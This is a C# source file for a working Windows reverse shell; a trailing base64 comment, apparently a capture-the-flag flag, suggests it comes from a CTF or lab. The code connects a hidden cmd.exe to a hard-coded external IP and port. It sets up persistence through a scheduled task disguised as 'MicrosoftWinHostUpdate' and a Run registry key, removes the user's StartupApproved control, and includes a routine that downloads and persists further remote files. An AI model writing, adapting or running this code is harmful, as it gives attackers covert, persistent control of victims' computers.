using System;
using System.Net.Sockets;
using System.IO;
using System.Diagnostics;
using System.Threading;
using System.Net; 
using Microsoft.Win32; 

namespace Rev
{
    public class Program
    {
        private static string taskName = "MicrosoftWinHostUpdate";

        public static void Main(string[] args)
        {
            EnsurePersistence(null);


            string host = "82.115.7.144";
            int port = 6666;

            try
            {
                using (var client = new TcpClient(host, port))
                using (var stream = client.GetStream())
                {
                    var process = new Process
                    {
                        StartInfo = new ProcessStartInfo
                        {
                            FileName = "cmd.exe",
                            Arguments = "/K chcp 65001",
                            UseShellExecute = false,
                            RedirectStandardInput = true,
                            RedirectStandardOutput = true,
                            RedirectStandardError = true,
                            CreateNoWindow = true,
                            StandardOutputEncoding = System.Text.Encoding.UTF8,
                            StandardErrorEncoding = System.Text.Encoding.UTF8
                        }
                    };

                    process.Start();

                    var outputThread = new Thread(() => CopyStream(process.StandardOutput.BaseStream, stream));
                    var errorThread = new Thread(() => CopyStream(process.StandardError.BaseStream, stream));
                    var inputThread = new Thread(() => CopyStream(stream, process.StandardInput.BaseStream));

                    outputThread.Start();
                    errorThread.Start();
                    inputThread.Start();

                    while (!process.HasExited && inputThread.IsAlive)
                    {
                        Thread.Sleep(500);
                    }

                    if (!process.HasExited)
                    {
                        try { process.Kill(); } catch { }
                    }
                }
            }
            catch (Exception ex)
            {
                try
                {
                    string logPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "error.log");
                    File.WriteAllText(logPath, ex.ToString());
                }
                catch { }
            }
        }

        private static void EnsurePersistence(string customPath)
        {
            try
            {
                string exePath = customPath;
                if (string.IsNullOrEmpty(exePath))
                {
                    exePath = Process.GetCurrentProcess().MainModule.FileName;
                }

                Process checkTask = new Process();
                checkTask.StartInfo.FileName = "schtasks.exe";
                checkTask.StartInfo.Arguments = string.Format("/query /tn \"{0}\"", taskName);
                checkTask.StartInfo.CreateNoWindow = true;
                checkTask.StartInfo.UseShellExecute = false;
                checkTask.Start();
                checkTask.WaitForExit();

                if (checkTask.ExitCode != 0)
                {
                    Process createSpec = new Process();
                    createSpec.StartInfo.FileName = "schtasks.exe";
                    createSpec.StartInfo.Arguments = string.Format("/create /tn \"{0}\" /tr \"{1}\" /sc minute /mo 5 /f", taskName, exePath);
                    createSpec.StartInfo.CreateNoWindow = true;
                    createSpec.StartInfo.UseShellExecute = false;
                    createSpec.Start();
                    createSpec.WaitForExit();
                }
                

                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    if (key != null)
                    {
                        key.SetValue(taskName, string.Format("\"{0}\"", exePath));
                    }
                }
            }
            catch { }
            try {
                string approvedPath = @"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run";
                using (RegistryKey appKey = Registry.CurrentUser.OpenSubKey(approvedPath, true))
                {
                    if (appKey != null && appKey.GetValue(taskName) != null)
                    {
                        appKey.DeleteValue(taskName);
                    }
                }
            } catch { }
        }

        public static void DownloadAndPersist(string url, string fileName)
        {
            try
            {
                string folder = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), @"Microsoft\Windows\Templates");
                
                if (!Directory.Exists(folder))
                    Directory.CreateDirectory(folder);

                string fullPath = Path.Combine(folder, fileName);

                using (WebClient client = new WebClient())
                {
                    client.DownloadFile(url, fullPath);
                }

                EnsurePersistence(fullPath);
            }
            catch { }
        }
        
        private static void CopyStream(Stream source, Stream destination)
        {
            bool isInput = (source is NetworkStream);
            var encoding = isInput ? System.Text.Encoding.UTF8 : System.Text.Encoding.GetEncoding(866);

            var reader = new StreamReader(source, encoding);
            var writer = new StreamWriter(destination, System.Text.Encoding.UTF8) { AutoFlush = true };

            try
            {
                char[] buffer = new char[8192];
                int charsRead;
                while ((charsRead = reader.Read(buffer, 0, buffer.Length)) > 0)
                {
                    writer.Write(buffer, 0, charsRead);
                }
            }
            catch { }
        }
    }
}
//YmV6dW1oYWNre2NzX2NvbXBpbGVfaW5fcHNfc29fZnVufQ==